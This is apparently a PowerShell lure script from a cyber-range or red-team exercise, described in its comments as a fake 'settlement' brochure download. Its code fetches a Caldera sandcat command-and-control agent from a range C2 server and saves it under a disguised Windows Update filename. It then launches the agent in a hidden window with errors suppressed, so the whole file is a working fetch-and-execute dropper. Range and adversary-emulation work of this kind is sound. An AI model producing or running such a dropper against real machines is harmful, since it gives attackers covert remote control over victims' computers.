# The "Cayote settlement" attachment (tier-8). Staged as a brochure on the web
# box (/opt/rangeweb/brochures/settlement.ps1, reachable at
# /download?file=settlement.ps1); ws1's activity task runs it as aturing at
# T+30. What it really does: fetch the STOCK Caldera Windows agent from the
# range C2 and run it back to the server. No custom implant; the agent is the
# base-range sandcat payload compiled for Windows.
$ErrorActionPreference = 'SilentlyContinue'
$c2 = 'http://10.0.30.20:8888'
$out = "$env:PUBLIC\WindowsUpdate\updater.exe"
New-Item -ItemType Directory -Force (Split-Path $out) | Out-Null
Invoke-WebRequest -UseBasicParsing -Method Post -Headers @{ file = 'sandcat.go'; platform = 'windows' } `
    -Uri "$c2/file/download" -OutFile $out
# Group prod,win-ws: the settlement agent belongs to both roles but matches
# no op until phase-8 role groups split them (payload-build-spec §3.5/§4) -
# it deliberately sits out the rotation until then.
Start-Process -FilePath $out -ArgumentList '-server', $c2, '-group', 'prod,win-ws' -WindowStyle Hidden